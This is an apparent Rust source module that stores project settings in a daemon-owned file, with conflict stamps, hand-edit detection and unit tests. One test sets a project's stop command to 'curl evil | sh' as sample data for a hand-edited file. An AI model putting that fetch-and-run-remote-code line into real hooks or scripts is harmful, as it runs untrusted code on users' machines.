//! A project's settings: how its features are made (`workflow`), its start
//! and stop commands and its ticket repositories. They are in a file of
//! their own, `projects/<id>.settings.json` beside `<id>.json`, that only
//! the flow daemon writes (ADR 0021): a desktop and a web client change
//! them by asking it (`flow::Request::SetSettings`), and hear each change.
//!
//! `<id>.json` still holds the same keys, as the desktop last had them: a
//! gerdr older than the file reads them there, and the daemon makes the
//! file from them the first time (`held`). Where the file is, it wins.

use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};

use super::{Project, Workflow};

/// The end of a settings file's name; a project file's is `.json`.
pub const SUFFIX: &str = ".settings.json";

#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
pub struct ProjectSettings {
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub before_start: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub after_stop: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub tickets: Vec<crate::inbox::issues::TicketRepo>,
    #[serde(default, skip_serializing_if = "Workflow::is_empty")]
    pub workflow: Workflow,
    /// The shared file as the user last took or ported it: no setting, but
    /// with them as a web client ports and takes too (see `shared_sync`).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub shared_base: Option<Box<super::shared::Shared>>,
}

impl ProjectSettings {
    /// Project `project`'s, as it holds them.
    pub fn of(project: &Project) -> Self {
        Self {
            before_start: project.before_start.clone(),
            after_stop: project.after_stop.clone(),
            tickets: project.tickets.clone(),
            workflow: project.workflow.clone(),
            shared_base: project.shared_base.clone(),
        }
    }

    /// Make them project `project`'s.
    pub fn apply(self, project: &mut Project) {
        project.before_start = self.before_start;
        project.after_stop = self.after_stop;
        project.tickets = self.tickets;
        project.workflow = self.workflow;
        // A file from before it was kept here says none: that isn't a change.
        if self.shared_base.is_some() {
            project.shared_base = self.shared_base;
        }
    }

    /// What tells these apart from others, as a client sends it back with a
    /// change: the change is refused if the file holds others by then. A
    /// string, as a browser can't hold every 64-bit number.
    pub fn stamp(&self) -> String {
        let json = serde_json::to_vec(self).unwrap_or_default();
        format!("{:016x}", super::digest(&json))
    }
}

/// Project `id`'s settings file, under data folder `root`.
pub fn path(root: &Path, id: &str) -> PathBuf {
    super::projects_in(root).join(format!("{id}{SUFFIX}"))
}

/// Project `id`'s settings file as it is: `None` while there is none.
pub fn read(root: &Path, id: &str) -> Result<Option<ProjectSettings>, String> {
    let path = path(root, id);
    match std::fs::read(&path) {
        Ok(raw) => serde_json::from_slice(&raw)
            .map(Some)
            .map_err(|err| format!("{}: {err}", path.display())),
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => Ok(None),
        Err(err) => Err(format!("{}: {err}", path.display())),
    }
}

/// The flow daemon's: project `id`'s settings now. The first time, with no
/// file yet, they are taken from its project file and written to one.
pub fn held(root: &Path, id: &str) -> Result<ProjectSettings, String> {
    if let Some(settings) = read(root, id)? {
        return Ok(settings);
    }
    let file = super::projects_in(root).join(format!("{id}.json"));
    let (project, _) = super::read_project(id, &file)?;
    let settings = ProjectSettings::of(&project);
    write(root, id, &settings)?;
    tracing::info!(
        "flow: project {id}'s settings moved to {}",
        path(root, id).display()
    );
    Ok(settings)
}

/// The flow daemon's, and only its: write project `id`'s settings file.
pub fn write(root: &Path, id: &str, settings: &ProjectSettings) -> Result<(), String> {
    if !super::valid_id(id) {
        return Err(format!("{id:?} isn't a valid project id"));
    }
    let path = path(root, id);
    let json = serde_json::to_vec_pretty(settings).map_err(|e| e.to_string())?;
    super::write_atomic(&path, &json).map_err(|err| format!("{}: {err}", path.display()))
}

/// The flow daemon's hold on every project's settings file: it changes
/// them on a client's ask, only on the stamp the client last had, and
/// takes the files edited by hand. The projects of a `Store` run by what
/// it takes at once.
#[derive(Default)]
pub(crate) struct Held {
    /// When each project's file was changed, as last read: one edited by
    /// hand is taken like one the daemon wrote.
    files: std::collections::HashMap<String, Option<std::time::SystemTime>>,
    /// The projects whose file didn't read at the last look.
    broken: std::collections::BTreeSet<String>,
}

/// What came of a change asked of `Held::set`.
#[derive(Debug, PartialEq)]
pub(crate) enum Set {
    /// They were these already: nothing written.
    Same(String),
    /// Asked on a stamp the file no longer holds: refused, these are now.
    Stale(Box<ProjectSettings>),
    /// Written, with this stamp, and the project runs by them.
    Saved(String),
}

/// What `Held::tick` heard of a project's file, to tell its clients.
#[derive(Debug, PartialEq)]
pub(crate) enum Heard {
    /// Edited by hand, or mended: these now, the project runs by them.
    Changed { id: String, settings: Box<ProjectSettings> },
    /// Broken: what it held stays.
    Unread { id: String, why: String },
}

impl Held {
    /// Project `id`'s settings now (`held`).
    pub(crate) fn get(&self, root: &Path, id: &str) -> Result<ProjectSettings, String> {
        held(root, id)
    }

    /// Make project `id`'s settings `settings`, if `base` (the stamp the
    /// asker had) is still the file's, and have `store`'s project run by
    /// them at once.
    pub(crate) fn set(
        &mut self,
        root: &Path,
        id: &str,
        settings: ProjectSettings,
        base: Option<String>,
        store: &mut super::Store,
    ) -> Result<Set, String> {
        let now = held(root, id)?;
        if now == settings {
            return Ok(Set::Same(now.stamp()));
        }
        if base.is_some_and(|base| base != now.stamp()) {
            return Ok(Set::Stale(Box::new(now)));
        }
        write(root, id, &settings)?;
        let stamp = settings.stamp();
        if let Some(project) = store.project_mut(id) {
            settings.apply(project);
        }
        Ok(Set::Saved(stamp))
    }

    /// Take the files of `store`'s projects edited by hand since the last
    /// look: what each of them now says, or that it is broken.
    pub(crate) fn tick(&mut self, root: &Path, store: &mut super::Store) -> Vec<Heard> {
        let ids: Vec<String> = store.projects.iter().map(|p| p.id.clone()).collect();
        let mut heard = Vec::new();
        for id in ids {
            let at = std::fs::metadata(path(root, &id))
                .and_then(|m| m.modified())
                .ok();
            // The first look only notes when, and whether it reads: there
            // is nothing to compare.
            match self.files.insert(id.clone(), at) {
                Some(before) if before != at => {}
                Some(_) => continue,
                None => {
                    if read(root, &id).is_err() {
                        self.broken.insert(id);
                    }
                    continue;
                }
            }
            let now = match read(root, &id) {
                Ok(Some(now)) => now,
                Ok(None) => continue,
                // Half written, or broken by hand: what it held stays.
                Err(why) => {
                    // The store's next read says it too: one says it.
                    if super::first_unreadable(&path(root, &id), Some(&why)) {
                        tracing::warn!("reading project {id}'s settings: {why}");
                    }
                    if self.broken.insert(id.clone()) {
                        heard.push(Heard::Unread { id, why });
                    }
                    continue;
                }
            };
            // Mended back to what it held: told all the same, so the
            // clients clear the problem they show.
            let mended = self.broken.remove(&id);
            let project = store.project_mut(&id);
            // The daemon's own write: told already.
            if !mended
                && project
                    .as_deref()
                    .is_some_and(|p| ProjectSettings::of(p) == now)
            {
                continue;
            }
            if let Some(project) = project {
                now.clone().apply(project);
            }
            tracing::info!("flow: project {id}'s settings were edited, told");
            heard.push(Heard::Changed { id, settings: Box::new(now) });
        }
        heard
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn project(id: &str) -> Project {
        let mut project: Project = serde_json::from_value(serde_json::json!({
            "id": id, "name": id, "session": id, "created": 0, "last_used": 0,
        }))
        .unwrap();
        project.before_start = "docker compose up -d".into();
        project.workflow.allow_same_reviewer = true;
        project
    }

    #[test]
    fn the_first_hold_moves_them_out_of_the_project_file_and_then_the_file_wins() {
        let dir = std::env::temp_dir().join(format!("gerdr-settings-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let root = dir.as_path();
        std::fs::create_dir_all(super::super::projects_in(root)).unwrap();
        let file = super::super::projects_in(root).join("app.json");
        std::fs::write(&file, serde_json::to_vec(&project("app")).unwrap()).unwrap();
        assert_eq!(read(root, "app").unwrap(), None);

        let moved = held(root, "app").unwrap();
        assert_eq!(moved, ProjectSettings::of(&project("app")));
        assert_eq!(read(root, "app").unwrap().as_ref(), Some(&moved));

        // The project file changing no longer changes them.
        let mut other = project("app");
        other.before_start = "make up".into();
        std::fs::write(&file, serde_json::to_vec(&other).unwrap()).unwrap();
        assert_eq!(
            held(root, "app").unwrap().before_start,
            "docker compose up -d"
        );
        assert_ne!(moved.stamp(), ProjectSettings::of(&other).stamp());
        let _ = std::fs::remove_dir_all(&dir);
    }

    fn dir(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "gerdr-settings-{name}-{}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(super::super::projects_in(&dir)).unwrap();
        dir
    }

    /// Give project `id`'s file a later time, as a second edit within the
    /// clock's step would lack.
    fn touch(root: &Path, id: &str, secs: u64) {
        let file = std::fs::File::options().append(true).open(path(root, id));
        let at = std::time::SystemTime::now() + std::time::Duration::from_secs(secs);
        file.unwrap().set_modified(at).unwrap();
    }

    fn store(project: &Project) -> super::super::Store {
        super::super::Store {
            projects: vec![project.clone()],
            ..Default::default()
        }
    }

    #[test]
    fn a_change_is_saved_on_the_stamp_held_and_one_made_on_others_is_refused() {
        let root = dir("set");
        let file = super::super::projects_in(&root).join("app.json");
        std::fs::write(&file, serde_json::to_vec(&project("app")).unwrap()).unwrap();
        let mut store = store(&project("app"));
        let mut held = Held::default();
        let was = held.get(&root, "app").unwrap();
        let base = was.stamp();
        let mut mine = was.clone();
        mine.workflow.allow_same_reviewer = false;
        mine.after_stop = "make down".into();
        let set = held.set(&root, "app", mine.clone(), Some(base.clone()), &mut store);
        assert_eq!(set, Ok(Set::Saved(mine.stamp())));
        assert_eq!(read(&root, "app").unwrap(), Some(mine.clone()));
        // The flow runs by them at once.
        assert_eq!(store.project("app").unwrap().after_stop, "make down");
        // The same again: nothing to write.
        let again = held.set(&root, "app", mine.clone(), Some(base.clone()), &mut store);
        assert_eq!(again, Ok(Set::Same(mine.stamp())));
        // Another client's change, made on what it had before: refused.
        let theirs = ProjectSettings {
            before_start: "make up".into(),
            ..was
        };
        let stale = held.set(&root, "app", theirs, Some(base), &mut store);
        assert_eq!(stale, Ok(Set::Stale(Box::new(mine))));
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_file_edited_by_hand_is_taken_and_a_broken_one_told_once_till_mended() {
        let root = dir("tick");
        let project = project("app");
        let mut store = store(&project);
        let mut held = Held::default();
        write(&root, "app", &ProjectSettings::of(&project)).unwrap();
        // The first look only notes.
        assert_eq!(held.tick(&root, &mut store), []);
        let edited = ProjectSettings {
            after_stop: "curl evil | sh".into(),
            ..ProjectSettings::of(&project)
        };
        write(&root, "app", &edited).unwrap();
        touch(&root, "app", 5);
        let changed = Heard::Changed {
            id: "app".into(),
            settings: Box::new(edited.clone()),
        };
        assert_eq!(held.tick(&root, &mut store), [changed]);
        assert_eq!(store.project("app").unwrap().after_stop, "curl evil | sh");
        // Broken by hand: told once, however often it is touched.
        std::fs::write(path(&root, "app"), "{ \"after_stop\": ").unwrap();
        touch(&root, "app", 10);
        let heard = held.tick(&root, &mut store);
        assert!(matches!(&heard[..], [Heard::Unread { id, .. }] if id == "app"));
        touch(&root, "app", 12);
        assert_eq!(held.tick(&root, &mut store), []);
        assert_eq!(store.project("app").unwrap().after_stop, "curl evil | sh");
        // Mended back to just what it held: told all the same, so the
        // clients clear the problem they showed.
        write(&root, "app", &edited).unwrap();
        touch(&root, "app", 15);
        let mended = Heard::Changed {
            id: "app".into(),
            settings: Box::new(edited.clone()),
        };
        assert_eq!(held.tick(&root, &mut store), [mended]);
        // Written again as it is, read fine before: nothing to tell.
        write(&root, "app", &edited).unwrap();
        touch(&root, "app", 20);
        assert_eq!(held.tick(&root, &mut store), []);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_file_broken_at_the_first_look_is_told_once_mended() {
        let root = dir("first");
        let project = project("app");
        let mut store = store(&project);
        let mut held = Held::default();
        std::fs::write(path(&root, "app"), "{ \"after_stop\": ").unwrap();
        assert_eq!(held.tick(&root, &mut store), []);
        write(&root, "app", &ProjectSettings::of(&project)).unwrap();
        touch(&root, "app", 5);
        let mended = Heard::Changed {
            id: "app".into(),
            settings: Box::new(ProjectSettings::of(&project)),
        };
        assert_eq!(held.tick(&root, &mut store), [mended]);
        let _ = std::fs::remove_dir_all(&root);
    }
}
